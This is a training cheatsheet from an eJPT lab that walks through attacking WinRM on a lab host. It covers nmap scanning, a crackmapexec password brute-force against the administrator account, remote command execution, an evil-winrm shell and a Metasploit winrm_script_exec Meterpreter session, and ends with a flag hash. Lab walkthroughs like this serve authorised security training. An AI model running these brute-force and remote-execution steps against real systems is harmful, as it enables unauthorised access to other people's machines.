---
id: "methodology/hostnetwork-penetration-testing-1-system-attack-windows-attacks-winrm"
title: "eJPT: Winrm"
module: "methodology"
tags: ["methodology", "hostnetwork-penetration-testing-1-system-attack-windows-attacks-winrm"]
source: "ejpt"
author: "eJPT community cheatsheet (INE/eLearnSecurity derived)"
license: "unspecified (attribution preserved, private KB use)"
origin: "local:eJPT"
---

> **Source:** eJPT community cheatsheet (INE/eLearnSecurity derived) | **License:** unspecified (attribution preserved, private KB use) | **Origin:** local:eJPT
> Curated into the Third Brain Sec corpus for authorised security research.

# 🔬WinRM

## Lab 1

> 🔬 [WinRM: Exploitation with Metasploit](https://attackdefense.com/challengedetails?cid=2026)
>
> - Target IP: `10.4.30.175`
> - **WinRM** exploitation
> - Dictionaries to use:
>   - `/usr/share/metasploit-framework/data/wordlists/common_users.txt`
>   - `/usr/share/metasploit-framework/data/wordlists/unix_passwords.txt`

### Enumeration

```bash
ping 10.4.30.175

nmap --top-ports 7000 10.4.30.175
```

```bash
PORT     STATE SERVICE
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

```bash
nmap -sV -p 5985 10.4.30.175
```

```bash
PORT     STATE SERVICE VERSION
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```


### CrackMapExec Brute-force

- Use [`crackmapexec`](https://www.kali.org/tools/crackmapexec/) tool to confirm WinRM is running on port `5985`

```bash
crackmapexec
```

```bash
crackmapexec winrm 10.4.30.175 -u administrator -p /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```


- Execute specific Windows commands

```bash
crackmapexec winrm 10.4.30.175 -u administrator -p tinkerbell -x "whoami"
crackmapexec winrm 10.4.30.175 -u administrator -p tinkerbell -x "systeminfo"
```


### evil-WinRM Shell

- Get a command shell session using `evil-winrm` tool

```bash
evil-winrm.rb -u administrator -p 'tinkerbell' -i 10.4.30.175
```


### Meterpreter Session

```bash
msfconsole
```

```bash
search winrm_script
use exploit/windows/winrm/winrm_script_exec
set RHOSTS 10.4.30.175
set USERNAME administrator
set PASSWORD tinkerbell
set FORCE_VBS true
exploit
```


<details>
<summary>Reveal Flag: 🚩</summary>


`3c716f95616eec677a7078f92657a230`


</details>

------
